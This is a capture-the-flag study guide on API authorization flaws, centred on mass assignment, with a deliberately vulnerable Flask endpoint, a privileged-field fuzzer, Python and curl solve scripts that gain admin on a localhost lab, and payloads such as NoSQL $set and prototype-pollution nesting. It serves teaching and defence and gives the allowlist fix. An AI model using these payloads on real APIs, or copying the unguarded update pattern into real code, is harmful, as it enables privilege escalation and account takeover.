# API Authorization Flaws (Mass Assignment / BOPLA / BFLA)

> **Category:** Web · Advanced · **Difficulty:** Intermediate · **Lab demo:** `solves/s38_massassign.py` (verified ✔)
> **Related:** [26 IDOR (BOLA)](../../challenge-types/idor/README.md) · [25 Access control (functions)](../../challenge-types/broken-access-control/README.md) · [31 Prototype pollution](../../challenge-types/prototype-pollution/README.md) · [05 API discovery](../../challenge-types/api-discovery/README.md)
> **Practice first:** exercise W38 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** APIs often bind request JSON straight onto data objects. OWASP API Top 10 (2023) names three authorization families; this guide focuses on the second, and the demo shows **mass assignment**:
  - **API1 BOLA:** object-level (whose object?): [26 IDOR](../../challenge-types/idor/README.md).
  - **API3 BOPLA:** object-**property**-level (which fields may you read or write?). Covers **mass assignment** (writing `role`, `isAdmin`, `balance`, `owner_id`) and **excessive data exposure** (responses include fields you shouldn't see).
  - **API5 BFLA:** function-level (which operations may your role call?): admin endpoints usable by users.
- **Objective:** Promote yourself, change prices or balances, take ownership, or read hidden fields.
- **Why organisers use it:** It's the most common modern API bug. The team's CNCC-2026 *IndigoNotes* solve combined NoSQL injection with mass assignment (see the [challenge index](../../../../KNOWLEDGE_INDEX.md#challenge-archive)).
- **Difficulty:** Intermediate.

## Recognition
- **Signals:**
  - Update/registration endpoints accepting JSON objects (`PATCH /users/me`, `PUT /profile`, `POST /register`).
  - **Responses echo the full object**, including fields the UI never lets you edit (`role`, `is_admin`, `credits`, `verified`, `org_id`). That's the best hint: it tells you the field names.
  - Framework hints: Rails (`params.permit` missing), Express/Mongoose (`Object.assign(user, req.body)`, `findByIdAndUpdate(id, req.body)`), Django REST serializers with `fields = '__all__'`, Spring auto-binding.
- **Descriptions:** "Update your profile", "Users can edit their own info", "Roles are managed by admins only".

## Prerequisites
- **Essential:** Code like `user.update(request.json)` or `Object.assign(user, req.body)` copies **every** key you send. Server-side allowlists of editable fields are the only fix.
- **Helpful (finding field names):** the object as returned in responses; API docs/specs; JS models; GraphQL types; error messages (`unknown field 'x'` vs silently accepted); other endpoints' responses (admin listings).
- **Advanced:** Nested objects (`{"profile":{"role":"admin"}}`), arrays (`"roles":["admin"]`), type confusion (`"is_admin":"true"` vs `true`), creating objects with someone else's `owner_id`, writing to fields during **registration** (often less protected than updates).

## Tools
| Tool | Use | Note |
|---|---|---|
| Burp Repeater | Add fields to JSON bodies | compare the echoed object |
| Param Miner ("Guess JSON params") | Discover accepted hidden fields | Burp extension |
| Arjun (JSON mode) | Parameter discovery | `arjun -u URL -m JSON` |
| Python requests | Scripted field fuzzing | see G |

### Scripts and automation
- **Privileged-field fuzzer:**
  ```python
  FIELDS = {"role": "admin", "is_admin": True, "isAdmin": True, "admin": True, "roles": ["admin"],
            "permissions": ["*"], "verified": True, "credits": 99999, "plan": "enterprise", "owner_id": 1}
  for k, v in FIELDS.items():
      r = requests.patch(URL, headers=H, json={k: v})
      print(f"{k:12} {r.status_code} {r.text[:100]}")
  ```
  Then re-check the privileged endpoint after each accepted field.

## Solving workflow
1. **Capture create/update requests** and the objects returned by any endpoint.
2. **List all fields** appearing in responses (yours and other objects), and highlight privilege-bearing ones (`role`, `admin`, `is_*`, `permissions`, `credits`, `price`, `owner`, `verified`, `plan`).
3. **Add one privileged field at a time** to the update (or registration) request with the target value. *Expect:* the echoed object shows the new value if it's assignable.
4. **Verify the effect** on authorization: call the admin endpoint, check the balance, etc.
5. **If not echoed:** test silently (send the field, then check behaviour). Try nested and alternate names (`isAdmin`, `is_admin`, `admin`, `role_id`).
6. **Also test BFLA:** call admin-only operations (`DELETE /users/2`, `GET /admin/stats`) with a user token. And excessive exposure: do list endpoints return hashed passwords, tokens or internal notes?

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Register, then update your email in your profile. Admin stats are for admins only."* Target: `http://localhost:5000/api/v1/`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/advanced.py:api_patch_me -->
_Vulnerable code: `challenges/web/scripts/lab/routes/advanced.py`_

```python
@bp.patch("/api/v1/users/me")
def api_patch_me():
    u = API_USERS.get(request.headers.get("Authorization", "").removeprefix("Bearer "))
    if not u:
        return {"error": "auth"}, 401
    u.update(request.get_json(silent=True) or {})            # binds every field: the bug
    return u
```
<!-- END lab-source routes/advanced.py:api_patch_me -->

**Solve script:**
<!-- BEGIN demo-code s38 -->
_File: `challenges/web/scripts/lab/solves/s38_massassign.py`_

```python
"""38 API authorization flaw: mass assignment (OWASP API3, broken object property level auth)."""
import requests
from common import BASE, step, show, find_flag, done

tok = requests.post(f"{BASE}/api/v1/register", json={"username": "player"}).json()["token"]
H = {"Authorization": f"Bearer {tok}"}
step("Admin endpoint refuses us")
show("stats", requests.get(f"{BASE}/api/v1/admin/stats", headers=H).text)
step("Normal profile update. The response echoes the WHOLE object, including 'role'")
show("patch email", requests.patch(f"{BASE}/api/v1/users/me", headers=H, json={"email": "p@x"}).json())
step("Send the field we're not supposed to control")
show("patch role", requests.patch(f"{BASE}/api/v1/users/me", headers=H, json={"role": "admin"}).json())
r = requests.get(f"{BASE}/api/v1/admin/stats", headers=H)
show("stats", r.text)
done(find_flag(r.text))
```
<!-- END demo-code s38 -->

**Actual output:**
<!-- BEGIN demo-output s38 -->
```text
$ python3 solves/s38_massassign.py
[*] Admin endpoint refuses us
    stats: {"error":"admin only"}
[*] Normal profile update. The response echoes the WHOLE object, including 'role'
    patch email: {'email': 'p@x', 'role': 'user', 'username': 'player'}
[*] Send the field we're not supposed to control
    patch role: {'email': 'p@x', 'role': 'admin', 'username': 'player'}
    stats: {"flag":"FLAG{mass_assignment_promoted_me}"}
[+] FLAG: FLAG{mass_assignment_promoted_me}
```
<!-- END demo-output s38 -->

**Interpretation:** The admin endpoint refuses us. A legitimate email update echoes the whole user object, **revealing the `role` field**. Sending `{"role":"admin"}` to the same endpoint is accepted and echoed back, and the admin endpoint now returns the flag.

**Why it works:** `u.update(request.json)` trusts the client to send only allowed keys. Fix: copy only an allowlist (`for k in ("email",): …`), or use DTO/serializer classes with explicit writable fields.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s38 -->
_File: `challenges/web/scripts/lab/solves/s38_massassign.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 38 Mass assignment from a Kali terminal: the PATCH response echoes `role`; send it yourself.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
tok=$(curl -s -H 'Content-Type: application/json' -d '{"username":"player"}' $T/api/v1/register | jq -r .token)
H="Authorization: Bearer $tok"
echo "[*] stats as user: $(curl -s -H "$H" $T/api/v1/admin/stats)"
curl -s -X PATCH -H "$H" -H 'Content-Type: application/json' -d '{"email":"p@x"}' $T/api/v1/users/me; echo
curl -s -X PATCH -H "$H" -H 'Content-Type: application/json' -d '{"role":"admin"}' $T/api/v1/users/me; echo
curl -s -H "$H" $T/api/v1/admin/stats | tee /tmp/wk/w38; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w38 | head -1)"
```
<!-- END demo-kali s38 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s38 -->
```text
$ bash solves/s38_massassign.sh
[*] stats as user: {"error":"admin only"}
{"email":"p@x","role":"user","username":"player"}

{"email":"p@x","role":"admin","username":"player"}

{"flag":"FLAG{mass_assignment_promoted_me}"}

[+] FLAG: FLAG{mass_assignment_promoted_me}
```
<!-- END demo-kali-output s38 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Guessing field names blind** when a response already lists them. Read every response first.
- **Wrong type:** `"true"` (string) may not equal `true` server-side. Try both.
- **Testing only updates:** registration and "create" endpoints often bind everything too.
- **Session caching:** some apps cache the role in the session/JWT. Log in again after the change.
- **Dead end:** extra fields are silently ignored and behaviour doesn't change for any candidate. An allowlist is in place.

### Advanced techniques and variations
- **Mongoose/NoSQL:** `{"$set": {"role": "admin"}}` when the body is passed to an update query unsanitised.
- **Nested privilege objects:** `{"settings": {"__proto__": …}}` ([31](../../challenge-types/prototype-pollution/README.md)) or `{"account": {"tier": "gold"}}`.
- **Array-based bypasses:** `"email": ["victim@x", "attacker@x"]` in reset flows ([29](../../challenge-types/password-reset-weaknesses/README.md)).
- **Version differences:** `/v1/` may lack the allowlist that `/v2/` has ([05](../../challenge-types/api-discovery/README.md)).

## Quick reference
| | |
|---|---|
| **Recognise** | JSON update/register endpoints; responses echo full objects with role-like fields |
| **First 3 actions** | read all responses for field names · add one privileged field per request · re-test the privileged endpoint |
| **Tools** | Burp Repeater, Param Miner, field-fuzz script |
| **Key payloads** | `{"role":"admin"}` · `{"is_admin":true}` · `{"$set":{"role":"admin"}}` · registration with extra fields |
| **Next steps** | admin access → flag; BFLA/BOLA checks |
| **Pitfalls** | not reading responses, types, cached roles |
